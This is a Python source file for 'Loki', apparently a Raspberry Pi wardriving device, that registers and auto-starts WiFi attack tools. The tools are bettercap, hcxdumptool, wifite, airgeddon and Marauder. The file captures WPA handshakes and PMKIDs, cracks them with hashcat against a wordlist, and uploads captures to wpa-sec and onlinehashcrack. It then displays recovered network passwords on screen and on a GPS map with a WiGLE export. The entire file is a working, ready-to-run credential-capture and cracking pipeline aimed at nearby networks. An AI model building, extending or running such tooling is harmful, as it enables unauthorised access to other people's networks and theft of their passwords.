"""Capture engine registry and auto-start supervisor for Loki.

Every capture engine from the Loki / pwnagotchi stack is registered here:

    daemons   bettercap, hcxdumptool, kismet, wifite, airgeddon, marauder, gps
    periodic  hcxtools (pcapng -> 22000), hashcat (22000 -> potfile)
    helpers   wpa-sec upload, onlinehashcrack upload, wigle export/upload,
              webgpsmap (GPS + handshake map)

On `on_start` the supervisor finds which binaries exist, launches the ones
that are installed automatically (all engines default to `enabled = true`,
`auto_start = true`), restarts daemons with linear backoff when they exit,
schedules the periodic jobs, and publishes per-engine status plus the newest
cracked credentials in `shared_state["capture_engines"]`.

Engines whose binary is absent are marked `missing` (with the package name in
the state) so the screen can show what still needs installing; run
`tools/install_capture_engines.sh` on the Pi to install all of them.
"""

from __future__ import annotations

import json
import logging
import os
import shutil
import subprocess
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Callable

logger = logging.getLogger("loki.capture")

try:
    from plugins.base import Plugin
except Exception:
    class Plugin:  # type: ignore[no-redef]
        def __init__(self, config=None):
            self.config = config

DEFAULT_RUN_DIR = "~/.local/share/loki/captures"
DEFAULT_IFACE = "wlan1"
DEFAULT_WORDLIST = "/home/loki/wordlists/my_custom_wordlist.txt"


# Paths and command builders

def resolve_paths(cfg: dict) -> dict[str, Path]:
    run_dir = Path(str(cfg.get("run_dir") or DEFAULT_RUN_DIR)).expanduser()
    handshakes = Path(str(cfg.get("handshake_dir") or (run_dir / "handshakes"))).expanduser()
    return {
        "run_dir": run_dir,
        "handshakes": handshakes,
        "pcapng": handshakes / "hcxdump.pcapng",
        "pmkid": handshakes / "handshakes.22000",
        "hashcat_potfile": handshakes / "hashcat.potfile",
        "gps_track": run_dir / "gps-track.json",
        "map_dir": run_dir / "webgpsmap",
    }


def _iface(cfg: dict, env: dict) -> str:
    return str(cfg.get("iface") or env.get("iface") or DEFAULT_IFACE)


def _wordlist(cfg: dict, env: dict) -> str:
    return str(cfg.get("wordlist") or env.get("wordlist") or DEFAULT_WORDLIST)


def build_bettercap(cfg: dict, env: dict) -> list[str]:
    iface = _iface(cfg, env)
    run_dir = env["paths"]["run_dir"]
    script = cfg.get("eval") or (
        f"set wifi.handshakes.file {run_dir}/handshakes; "
        "wifi.recon on; net.probe on; events.stream off; ticker on"
    )
    return [env["binary"], "-iface", iface, "-eval", script]


def build_hcxdumptool(cfg: dict, env: dict) -> list[str]:
    return [
        env["binary"],
        "-i", _iface(cfg, env),
        "-o", str(env["paths"]["pcapng"]),
        "--enable_status=3",
    ]


def build_kismet(cfg: dict, env: dict) -> list[str]:
    log_dir = cfg.get("log_prefix") or str(env["paths"]["run_dir"] / "kismet")
    return [
        env["binary"],
        "-c", f"{_iface(cfg, env)}:name=loki",
        "--no-ncurses",
        "--log-prefix", log_dir,
        "--log-types", "kismet,pcapng",
    ]


def build_wifite(cfg: dict, env: dict) -> list[str]:
    return [
        env["binary"],
        "--interface", _iface(cfg, env),
        "--kill",
        "--no-crack",
    ]


def build_airgeddon(cfg: dict, env: dict) -> list[str]:
    return [env["binary"], "--interface", _iface(cfg, env)]


def build_marauder(cfg: dict, env: dict) -> list[str]:
    port = str(cfg.get("port") or "/dev/ttyUSB0")
    command = str(cfg.get("command") or "scanall")
    return [env["binary"], "--port", port, "--command", command]


def build_hcxtools(cfg: dict, env: dict) -> list[str] | None:
    pcapng = env["paths"]["pcapng"]
    if not Path(pcapng).exists():
        return None
    return [env["binary"], "-o", str(env["paths"]["pmkid"]), str(pcapng)]


def build_hashcat(cfg: dict, env: dict) -> list[str] | None:
    pmkid = env["paths"]["pmkid"]
    if not Path(pmkid).exists():
        return None
    return [
        env["binary"],
        "-m", "22000",
        str(pmkid),
        _wordlist(cfg, env),
        "--potfile-path", str(env["paths"]["hashcat_potfile"]),
        "--quiet",
    ]


def build_gps(cfg: dict, env: dict) -> list[str]:
    track = env["paths"]["gps_track"]
    return [env["binary"], "-w", "-o", str(track)]


# Built-in helper engines (no external binary required)

def _capture_files(paths: dict) -> list[Path]:
    handshakes = Path(paths["handshakes"])
    if not handshakes.exists():
        return []
    files: list[Path] = []
    for pattern in ("*.pcap", "*.pcapng", "*.22000"):
        files.extend(handshakes.glob(pattern))
    return sorted(set(files))


def _helper_wpa_sec(cfg: dict, env: dict) -> dict:
    key = str(cfg.get("api_key") or os.environ.get("LOKI_WPA_SEC_API_KEY", "") or "")
    if not key:
        return {"status": "unconfigured", "detail": "set api_key or LOKI_WPA_SEC_API_KEY"}
    files = _capture_files(env["paths"])
    if not files:
        return {"status": "idle", "detail": "no captures yet"}
    try:
        import requests
    except ImportError:
        return {"status": "error", "detail": "requests is not installed"}
    url = str(cfg.get("url") or "https://wpa-sec.stanev.org/")
    uploaded: set = env["uploaded"]
    sent = 0
    for path in files:
        if str(path) in uploaded:
            continue
        try:
            with open(path, "rb") as fh:
                response = requests.post(
                    url,
                    data={"key": key},
                    files={"file": (path.name, fh)},
                    timeout=30,
                )
            if 200 <= response.status_code < 300:
                uploaded.add(str(path))
                sent += 1
        except Exception as exc:  # network failure
            return {"status": "error", "detail": f"upload failed: {exc}"}
    if sent:
        return {"status": "ok", "detail": f"uploaded {sent} capture file(s)"}
    return {"status": "ok", "detail": "all captures already uploaded"}


def _helper_onlinehashcrack(cfg: dict, env: dict) -> dict:
    email = str(cfg.get("email") or "")
    if not email:
        return {"status": "unconfigured", "detail": "set email for onlinehashcrack"}
    files = [p for p in _capture_files(env["paths"]) if p.suffix in (".22000", ".pcapng", ".pcap")]
    if not files:
        return {"status": "idle", "detail": "no captures yet"}
    try:
        import requests
    except ImportError:
        return {"status": "error", "detail": "requests is not installed"}
    url = str(cfg.get("url") or "https://onlinehashcrack.com/")
    uploaded: set = env["uploaded"]
    sent = 0
    for path in files:
        if str(path) in uploaded:
            continue
        try:
            with open(path, "rb") as fh:
                response = requests.post(
                    url,
                    data={"email": email},
                    files={"hash": (path.name, fh)},
                    timeout=30,
                )
            if 200 <= response.status_code < 300:
                uploaded.add(str(path))
                sent += 1
        except Exception as exc:
            return {"status": "error", "detail": f"upload failed: {exc}"}
    if sent:
        return {"status": "ok", "detail": f"uploaded {sent} file(s)"}
    return {"status": "ok", "detail": "no new files to upload"}


def _read_gps(paths: dict) -> dict | None:
    track = Path(paths["gps_track"])
    if not track.exists():
        return None
    fix: dict | None = None
    try:
        for line in track.read_text(encoding="utf-8", errors="replace").splitlines():
            try:
                record = json.loads(line)
            except ValueError:
                continue
            if record.get("class") == "TPV" and "lat" in record and "lon" in record:
                fix = {"lat": record.get("lat"), "lon": record.get("lon")}
    except OSError:
        return None
    return fix


def _helper_webgpsmap(cfg: dict, env: dict) -> dict:
    paths = env["paths"]
    map_dir = Path(paths["map_dir"])
    map_dir.mkdir(parents=True, exist_ok=True)
    fix = _read_gps(paths)
    captures = [p.name for p in _capture_files(paths)]
    cracks = parse_potfiles(paths, limit=50)
    payload = {
        "updated": time.time(),
        "location": fix,
        "captures": captures,
        "cracks": cracks,
    }
    (map_dir / "captures.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")
    rows = "".join(
        f"<li>{c.get('ssid', '?')} — {c.get('passwd', '?')}</li>" for c in cracks
    )
    if fix:
        src = (
            "https://www.openstreetmap.org/export/embed.html?bbox="
            f"{fix['lon'] - 0.01:.5f}%2C{fix['lat'] - 0.01:.5f}%2C"
            f"{fix['lon'] + 0.01:.5f}%2C{fix['lat'] + 0.01:.5f}"
            "&layer=mapnik"
        )
        map_html = f'<iframe src="{src}" style="width:100%;height:320px;border:0"></iframe>'
    else:
        map_html = "<p>No GPS fix yet.</p>"
    page = (
        "<!doctype html><meta charset='utf-8'><title>Loki webgpsmap</title>"
        "<h1>Loki captures</h1>"
        f"{map_html}"
        f"<p>{len(captures)} capture file(s)</p><ul>{rows}</ul>"
    )
    index = map_dir / "index.html"
    index.write_text(page, encoding="utf-8")
    return {"status": "ok", "detail": f"{index} ({len(captures)} files, {len(cracks)} cracks)"}


def _helper_wigle(cfg: dict, env: dict) -> dict:
    paths = env["paths"]
    run_dir = Path(paths["run_dir"])
    run_dir.mkdir(parents=True, exist_ok=True)
    fix = _read_gps(paths) or {}
    lat = fix.get("lat", "")
    lon = fix.get("lon", "")
    cracks = parse_potfiles(paths, limit=200)
    lines = [
        "MAC,SSID,AuthMode,FirstSeen,Channel,RSSI,CurrentLatitude,CurrentLongitude,AltitudeMeters,AccuracyMeters,Type"
    ]
    for crack in cracks:
        ssid = str(crack.get("ssid", "")).replace(",", " ")
        lines.append(
            f"{crack.get('mac', '')},{ssid},[WPA2-PSK],{int(time.time())},,{crack.get('rssi', '')},"
            f"{lat},{lon},0,0,WIFI"
        )
    csv_path = run_dir / "wigle.csv"
    csv_path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    api_name = str(cfg.get("api_name") or os.environ.get("WIGLE_API_NAME", "") or "")
    api_token = str(cfg.get("api_token") or os.environ.get("WIGLE_API_TOKEN", "") or "")
    if not (api_name and api_token):
        return {"status": "ok", "detail": f"exported {len(cracks)} rows to {csv_path}"}
    try:
        import requests
    except ImportError:
        return {"status": "error", "detail": "requests is not installed"}
    try:
        with open(csv_path, "rb") as fh:
            response = requests.post(
                "https://api.wigle.net/api/v2/file/upload",
                auth=(api_name, api_token),
                files={"file": (csv_path.name, fh)},
                timeout=60,
            )
        return {
            "status": "ok" if 200 <= response.status_code < 300 else "error",
            "detail": f"wigle upload HTTP {response.status_code}",
        }
    except Exception as exc:
        return {"status": "error", "detail": f"wigle upload failed: {exc}"}


# Potfile parsing (shared by UI + webgpsmap/wigle helpers)

def parse_potfile_line(line: str, source: str = "") -> dict | None:
    """Parse one hashcat-22000 or wpa-sec style potfile line."""
    line = (line or "").strip()
    if not line:
        return None
    if line.startswith("WPA*"):
        parts = line.split("*")
        ssid = ""
        passwd = ""
        if len(parts) > 5:
            try:
                ssid = bytes.fromhex(parts[5]).decode("utf-8", "replace")
            except ValueError:
                ssid = parts[5]
        if len(parts) > 6:
            passwd = parts[6]
            # hashcat stores the recovered PSK hex-encoded in some versions.
            try:
                decoded = bytes.fromhex(passwd).decode("utf-8")
                if decoded and all(32 <= ord(ch) < 127 for ch in decoded):
                    passwd = decoded
            except (ValueError, UnicodeDecodeError):
                pass
        return {
            "ssid": ssid,
            "passwd": passwd,
            "mac": parts[3] if len(parts) > 3 else "",
            "client": parts[4] if len(parts) > 4 else "",
            "pmkid": parts[2] if len(parts) > 2 else "",
            "source": source,
            "raw": line,
        }
    sep = ":" if ":" in line else ("*" if "*" in line else None)
    if sep is None:
        return None
    parts = [part.strip() for part in line.split(sep)]
    if len(parts) >= 4:
        return {
            "ssid": parts[-2],
            "passwd": parts[-1],
            "mac": parts[-4],
            "client": parts[-3],
            "source": source,
            "raw": line,
        }
    if len(parts) == 3:
        return {
            "ssid": parts[1],
            "passwd": parts[2],
            "mac": parts[0],
            "client": "",
            "source": source,
            "raw": line,
        }
    if len(parts) == 2:
        return {
            "ssid": parts[0],
            "passwd": parts[1],
            "mac": "",
            "client": "",
            "source": source,
            "raw": line,
        }
    return None


def _potfile_paths(paths: dict) -> list[Path]:
    candidates: list[Path] = []
    for directory in (Path(paths["handshakes"]), Path(paths["run_dir"])):
        if not directory.exists():
            continue
        candidates.extend(directory.glob("*potfile*"))
        candidates.extend(directory.glob("*.potfile"))
    return sorted(set(p for p in candidates if p.is_file()))


def parse_potfiles(paths: dict, limit: int = 20) -> list[dict]:
    """Return newest-first cracked credentials from every potfile."""
    files = _potfile_paths(paths)
    files.sort(key=lambda p: p.stat().st_mtime if p.exists() else 0, reverse=True)
    cracks: list[dict] = []
    seen: set = set()
    for path in files:
        try:
            lines = path.read_text(encoding="utf-8", errors="replace").splitlines()
        except OSError:
            continue
        for raw in reversed(lines):
            parsed = parse_potfile_line(raw, source=path.name)
            if not parsed:
                continue
            key = (parsed.get("ssid"), parsed.get("passwd"))
            if key in seen:
                continue
            seen.add(key)
            cracks.append(parsed)
            if len(cracks) >= limit:
                return cracks
    return cracks


# Engine registry

@dataclass(frozen=True)
class EngineSpec:
    name: str
    summary: str
    binaries: tuple[str, ...]
    mode: str  # "daemon" | "periodic" | "helper"
    install: str = ""
    interval: float = 0.0
    build: Callable[[dict, dict], list[str] | None] | None = None
    handler: Callable[[dict, dict], dict] | None = None


ENGINES: tuple[EngineSpec, ...] = (
    EngineSpec(
        "bettercap", "WiFi recon + handshake capture (API engine)",
        ("bettercap",), "daemon",
        install="apt install bettercap", build=build_bettercap,
    ),
    EngineSpec(
        "hcxdumptool", "PMKID + handshake dumper",
        ("hcxdumptool",), "daemon",
        install="apt install hcxdumptool", build=build_hcxdumptool,
    ),
    EngineSpec(
        "kismet", "Passive sniffer + GPS wardriving",
        ("kismet",), "daemon",
        install="apt install kismet", build=build_kismet,
    ),
    EngineSpec(
        "wifite", "Automated Wifite2 attack loop",
        ("wifite", "wifite2"), "daemon",
        install="pip install wifite or git clone wifite2", build=build_wifite,
    ),
    EngineSpec(
        "airgeddon", "Airgeddon attack menu engine",
        ("airgeddon", "airgeddon.sh"), "daemon",
        install="git clone https://github.com/v1s1t0r1sh3r3/airgeddon", build=build_airgeddon,
    ),
    EngineSpec(
        "marauder", "ESP32 Marauder over USB serial / Flipper",
        ("marauder",), "daemon",
        install="https://github.com/justcallmekoko/ESP32Marauder", build=build_marauder,
    ),
    EngineSpec(
        "gps", "gpsd track logger (feeds webgpsmap)",
        ("gpspipe",), "daemon",
        install="apt install gpsd gpsd-clients", build=build_gps,
    ),
    EngineSpec(
        "hcxtools", "Convert pcapng captures to hashcat 22000",
        ("hcxpcapngtool",), "periodic", interval=60.0,
        install="apt install hcxtools", build=build_hcxtools,
    ),
    EngineSpec(
        "hashcat", "GPU/CPU crack of 22000 hashes",
        ("hashcat",), "periodic", interval=300.0,
        install="apt install hashcat", build=build_hashcat,
    ),
    EngineSpec(
        "wpa_sec", "Upload captures to wpa-sec + fetch cracks",
        (), "helper", interval=120.0, handler=_helper_wpa_sec,
    ),
    EngineSpec(
        "onlinehashcrack", "Upload captures to onlinehashcrack",
        (), "helper", interval=300.0, handler=_helper_onlinehashcrack,
    ),
    EngineSpec(
        "webgpsmap", "Render captures + GPS fix to webgpsmap HTML",
        (), "helper", interval=30.0, handler=_helper_webgpsmap,
    ),
    EngineSpec(
        "wigle", "Export/upload WiGLE wardriving CSV",
        (), "helper", interval=600.0, handler=_helper_wigle,
    ),
)


# Supervisor

class CaptureEngineSupervisor:
    """Launch, restart and report every configured capture engine."""

    def __init__(
        self,
        config: dict | None = None,
        specs: tuple[EngineSpec, ...] | list[EngineSpec] | None = None,
        proc_factory: Callable[..., Any] | None = None,
        which: Callable[[str], str | None] | None = None,
        clock: Callable[[], float] | None = None,
    ) -> None:
        self.config = dict(config or {})
        self.specs = list(specs if specs is not None else ENGINES)
        self._proc_factory = proc_factory or subprocess.Popen
        self._which = which or shutil.which
        self._clock = clock or time.monotonic
        self.paths = resolve_paths(self.config)
        self.run_dir: Path = self.paths["run_dir"]
        self.iface = str(self.config.get("iface") or DEFAULT_IFACE)
        self.wordlist = str(self.config.get("wordlist") or DEFAULT_WORDLIST)
        self._procs: dict[str, Any] = {}
        self._logs: dict[str, Any] = {}
        self._uploads: dict[str, set] = {}
        self._status: dict[str, dict] = {
            spec.name: self._blank(spec) for spec in self.specs
        }
        self._started = False

    @staticmethod
    def _blank(spec: EngineSpec) -> dict:
        return {
            "name": spec.name,
            "summary": spec.summary,
            "mode": spec.mode,
            "status": "pending",
            "binary": "",
            "pid": None,
            "runs": 0,
            "restarts": 0,
            "last_exit": None,
            "last_error": None,
            "last_run": None,
            "next_run": None,
            "last_result": None,
            "command": [],
            "install": spec.install,
        }

    def _engine_cfg(self, name: str) -> dict:
        engines = self.config.get("engines")
        if isinstance(engines, dict):
            section = engines.get(name)
            if isinstance(section, dict):
                return section
        return {}

    def _env(self, spec: EngineSpec, cfg: dict, binary: str) -> dict:
        return {
            "binary": binary,
            "iface": self.iface,
            "wordlist": self.wordlist,
            "paths": self.paths,
            "run_dir": str(self.run_dir),
            "config": cfg,
            "uploaded": self._uploads.setdefault(spec.name, set()),
        }

    def _resolve_binary(self, spec: EngineSpec, cfg: dict) -> str | None:
        explicit = cfg.get("bin")
        if explicit:
            return str(explicit)
        for candidate in spec.binaries:
            found = self._which(candidate)
            if found:
                return found
        return None

    def _auto_start(self, spec: EngineSpec, cfg: dict) -> bool:
        if not self.config.get("enabled", True):
            return False
        if cfg.get("enabled") is False:
            return False
        return bool(cfg.get("auto_start", self.config.get("auto_start", True)))

    # lifecycle

    def start(self, now: float | None = None) -> None:
        now = self._clock() if now is None else now
        self._started = True
        for spec in self.specs:
            st = self._status[spec.name]
            cfg = self._engine_cfg(spec.name)
            if not self.config.get("enabled", True) or cfg.get("enabled") is False:
                st["status"] = "disabled"
                continue
            if spec.mode == "helper":
                if self._auto_start(spec, cfg):
                    st["status"] = "idle"
                    st["next_run"] = now
                continue
            binary = self._resolve_binary(spec, cfg)
            st["binary"] = binary or ""
            if not binary:
                st["status"] = "missing"
                continue
            if not self._auto_start(spec, cfg):
                st["status"] = "idle"
                continue
            if not self._launch(spec, cfg, binary, now) and st["status"] == "waiting":
                st["next_run"] = now + self._retry_delay(spec, cfg)

    def _retry_delay(self, spec: EngineSpec, cfg: dict) -> float:
        try:
            return float(cfg.get("retry_interval", self.config.get("retry_interval", 15.0)))
        except (TypeError, ValueError):
            return 15.0

    def tick(self, now: float | None = None) -> None:
        now = self._clock() if now is None else now
        for spec in self.specs:
            st = self._status[spec.name]
            if st["status"] in ("disabled", "stopped"):
                continue
            cfg = self._engine_cfg(spec.name)
            if spec.mode == "helper":
                due = st.get("next_run")
                if due is not None and now >= due:
                    self._run_helper(spec, cfg, now)
                continue
            proc = self._procs.get(spec.name)
            if proc is not None:
                rc = proc.poll()
                if rc is None:
                    continue
                self._reap(spec, cfg, st, rc, now)
                continue
            due = st.get("next_run")
            if due is not None and now >= due and st["status"] in ("restarting", "idle", "waiting"):
                binary = st.get("binary") or self._resolve_binary(spec, cfg)
                if not binary:
                    st["status"] = "missing"
                    st["next_run"] = None
                    continue
                launched = self._launch(spec, cfg, binary, now)
                if not launched and st["status"] == "waiting":
                    st["next_run"] = now + self._retry_delay(spec, cfg)

    def stop(self) -> None:
        for name, proc in list(self._procs.items()):
            try:
                proc.terminate()
                try:
                    proc.wait(timeout=2)
                except Exception:
                    kill = getattr(proc, "kill", None)
                    if callable(kill):
                        kill()
            except Exception:
                logger.debug("Failed terminating %s", name, exc_info=True)
            self._close_log(name)
            st = self._status.get(name)
            if st is not None:
                st["status"] = "stopped"
                st["pid"] = None
                st["next_run"] = None
        self._procs.clear()
        for st in self._status.values():
            if st["status"] in ("idle", "waiting", "restarting", "pending"):
                st["status"] = "stopped"

    # launching

    def _launch(self, spec: EngineSpec, cfg: dict, binary: str, now: float | None = None) -> bool:
        now = self._clock() if now is None else now
        st = self._status[spec.name]
        env = self._env(spec, cfg, binary)
        try:
            cmd = spec.build(cfg, env) if spec.build is not None else None
        except Exception as exc:
            st["status"] = "error"
            st["last_error"] = f"{type(exc).__name__}: {exc}"
            return False
        if not cmd:
            st["status"] = "waiting"
            st["command"] = []
            return False

        log_path = self.run_dir / "logs" / f"{spec.name}.log"
        log_handle = None
        try:
            log_path.parent.mkdir(parents=True, exist_ok=True)
            self.paths["handshakes"].mkdir(parents=True, exist_ok=True)
            log_handle = open(log_path, "ab", buffering=0)
            proc = self._proc_factory(
                cmd,
                stdin=subprocess.DEVNULL,
                stdout=log_handle,
                stderr=subprocess.STDOUT,
                cwd=str(self.run_dir),
            )
        except Exception as exc:
            if log_handle is not None:
                try:
                    log_handle.close()
                except Exception:
                    pass
            st["status"] = "error"
            st["last_error"] = f"{type(exc).__name__}: {exc}"
            return False
        self._procs[spec.name] = proc
        self._logs[spec.name] = log_handle
        st["status"] = "running"
        st["pid"] = getattr(proc, "pid", None)
        st["runs"] = int(st["runs"]) + 1
        st["last_run"] = now
        st["last_error"] = None
        st["command"] = [str(part) for part in cmd]
        return True

    def _reap(self, spec: EngineSpec, cfg: dict, st: dict, rc: Any, now: float) -> None:
        self._close_log(spec.name)
        self._procs.pop(spec.name, None)
        st["pid"] = None
        st["last_exit"] = rc
        if spec.mode == "daemon":
            if rc not in (0, None):
                st["last_error"] = f"exit code {rc}"
            allow_restart = bool(cfg.get("restart", self.config.get("restart", True)))
            max_restarts = int(cfg.get("max_restarts", self.config.get("max_restarts", 5)))
            if allow_restart and st["restarts"] < max_restarts and self._auto_start(spec, cfg):
                backoff = float(cfg.get("restart_backoff", self.config.get("restart_backoff", 5)))
                delay = backoff * (st["restarts"] + 1)
                st["restarts"] = int(st["restarts"]) + 1
                st["status"] = "restarting"
                st["next_run"] = now + delay
            else:
                st["status"] = "failed" if rc not in (0, None) else "exited"
                st["next_run"] = None
            return
        # periodic job finished
        st["status"] = "idle"
        if rc not in (0, None):
            st["last_error"] = f"exit code {rc}"
        interval = float(cfg.get("interval", spec.interval or 60))
        st["next_run"] = now + interval if interval > 0 else None

    def _run_helper(self, spec: EngineSpec, cfg: dict, now: float) -> None:
        st = self._status[spec.name]
        st["runs"] = int(st["runs"]) + 1
        st["last_run"] = now
        env = self._env(spec, cfg, "")
        try:
            result = spec.handler(cfg, env) if spec.handler is not None else {}
            result = result or {}
            status = str(result.get("status", "ok"))
            detail = str(result.get("detail", ""))
            st["status"] = status if status in ("ok", "idle", "unconfigured", "error") else "ok"
            st["last_result"] = detail
            st["last_error"] = detail if status == "error" else None
        except Exception as exc:
            st["status"] = "error"
            st["last_error"] = f"{type(exc).__name__}: {exc}"
        interval = float(cfg.get("interval", spec.interval or 60))
        st["next_run"] = now + interval if interval > 0 else None

    def _close_log(self, name: str) -> None:
        handle = self._logs.pop(name, None)
        if handle is not None:
            try:
                handle.close()
            except Exception:
                pass

    # reporting

    def cracks(self, limit: int = 20) -> list[dict]:
        return parse_potfiles(self.paths, limit=limit)

    @property
    def state(self) -> dict:
        engines = {name: dict(st) for name, st in self._status.items()}
        summary = {"total": len(engines)}
        for key in (
            "running", "missing", "unconfigured", "idle", "disabled", "error",
            "failed", "waiting", "restarting", "exited", "stopped", "ok", "pending",
        ):
            summary[key] = sum(1 for st in engines.values() if st["status"] == key)
        summary["active"] = summary["total"] - summary["disabled"] - summary["missing"]
        return {
            "summary": summary,
            "engines": engines,
            "run_dir": str(self.run_dir),
            "iface": self.iface,
            "cracks": self.cracks(limit=8),
        }

    def status_line(self) -> str:
        snapshot = self.state
        summary = snapshot["summary"]
        parts = [f"CAP {summary['running']} run/{summary['total']}"]
        if summary["missing"]:
            parts.append(f"{summary['missing']} missing")
        errors = summary["error"] + summary["failed"]
        if errors:
            parts.append(f"{errors} err")
        cracks = snapshot["cracks"]
        if cracks:
            parts.append(f"crack {cracks[0].get('ssid', '?')}")
        return " | ".join(parts)

    def render(self, width: int, height: int) -> Any:
        """Compose a capture-engine status panel (Pillow Image or None)."""
        try:
            from PIL import Image, ImageDraw, ImageFont
        except Exception:
            return None
        image = Image.new("RGB", (width, height), (8, 12, 22))
        draw = ImageDraw.Draw(image)
        try:
            font = ImageFont.truetype("DejaVuSans.ttf", 12)
        except Exception:
            try:
                font = ImageFont.load_default(size=12)
            except Exception:
                font = ImageFont.load_default()
        snapshot = self.state
        summary = snapshot["summary"]
        draw.text(
            (10, 8),
            f"CAPTURE ENGINES  run {summary['running']}/{summary['total']}  missing {summary['missing']}",
            font=font,
            fill=(120, 255, 170),
        )
        colors = {
            "running": (80, 240, 120), "ok": (80, 240, 120),
            "idle": (240, 200, 70), "waiting": (240, 200, 70), "restarting": (240, 160, 50),
            "unconfigured": (240, 200, 70), "missing": (230, 80, 80),
            "error": (230, 80, 80), "failed": (230, 80, 80),
            "disabled": (110, 110, 120), "exited": (160, 160, 170), "stopped": (110, 110, 120),
        }
        row_h = 17
        y = 28
        max_rows = max(1, (height - y - 34) // row_h)
        items = list(snapshot["engines"].items())
        shown = items[:max_rows]
        for name, engine in shown:
            color = colors.get(engine["status"], (200, 200, 200))
            draw.ellipse((12, y + 4, 20, y + 12), fill=color)
            label = f"{name:<14} {engine['status']}"
            if engine.get("last_error"):
                label += f"  {str(engine['last_error'])[:22]}"
            draw.text((28, y), label[:64], font=font, fill=(220, 230, 240))
            y += row_h
        if len(items) > len(shown):
            draw.text((28, y), f"+{len(items) - len(shown)} more", font=font, fill=(160, 170, 190))
            y += row_h
        cracks = snapshot["cracks"]
        if cracks:
            crack = cracks[0]
            draw.text(
                (10, height - 42),
                f"CRACK {crack.get('ssid', '?')}: {crack.get('passwd', '?')}"[:74],
                font=font,
                fill=(255, 210, 90),
            )
        return image


# Loki plugin wrapper

class CaptureEnginesPlugin(Plugin):
    """Plugin entry point: starts the supervisor on boot and on every tick."""

    def __init__(self, config=None):
        super().__init__(config)
        self.supervisor: CaptureEngineSupervisor | None = None
        self._ui = None
        self._cached_state: dict | None = None
        self._last_tick = 0.0
        self._tick_interval = 0.5

    def on_start(self, loki) -> None:
        cfg = self.config if isinstance(self.config, dict) else {}
        try:
            self._tick_interval = float(cfg.get("tick_interval", 0.5))
        except (TypeError, ValueError):
            self._tick_interval = 0.5
        self.supervisor = CaptureEngineSupervisor(cfg)
        try:
            self.supervisor.start()
        except Exception:
            logger.exception("Capture engine supervisor failed to start")
        ui = getattr(loki, "ui", None) if loki is not None else None
        if ui is not None:
            self._ui = ui
            register = getattr(ui, "register_renderer", None)
            if callable(register):
                register("capture_engines", self._render, priority=5)
        self._publish()

    def on_tick(self, shared_state) -> None:
        if self.supervisor is None:
            return
        now = time.monotonic()
        if now - self._last_tick >= self._tick_interval:
            self._last_tick = now
            try:
                self.supervisor.tick()
            except Exception:
                logger.exception("Capture engine tick failed")
            self._publish()

    def on_stop(self) -> None:
        if self.supervisor is not None:
            try:
                self.supervisor.stop()
            except Exception:
                logger.exception("Capture engine supervisor stop failed")
        self._publish()
        if self._ui is not None:
            unregister = getattr(self._ui, "unregister_renderer", None)
            if callable(unregister):
                unregister("capture_engines")
            set_status = getattr(self._ui, "set_status", None)
            if callable(set_status):
                set_status("")
            remove_chip = getattr(self._ui, "remove_chip", None)
            if callable(remove_chip):
                remove_chip("capture_engines")

    def _publish(self) -> None:
        if self.supervisor is None:
            return
        try:
            snapshot = self.supervisor.state
        except Exception:
            logger.exception("Capture engine state snapshot failed")
            return
        self._cached_state = snapshot
        if self._ui is not None:
            line = self.supervisor.status_line()
            set_status = getattr(self._ui, "set_status", None)
            if callable(set_status):
                try:
                    set_status(line)
                except Exception:
                    logger.debug("Could not update UI status line", exc_info=True)
            set_chip = getattr(self._ui, "set_chip", None)
            if callable(set_chip):
                try:
                    set_chip("capture_engines", line, color=(255, 200, 90))
                except Exception:
                    logger.debug("Could not update capture chip", exc_info=True)

    def _render(self, width: int, height: int):
        if self.supervisor is None:
            return None
        return self.supervisor.render(width, height)

    @property
    def state(self) -> dict | None:
        return self._cached_state


Plugin = CaptureEnginesPlugin  # type: ignore[misc]

__all__ = [
    "ENGINES",
    "CaptureEngineSupervisor",
    "CaptureEnginesPlugin",
    "EngineSpec",
    "parse_potfile_line",
    "parse_potfiles",
]
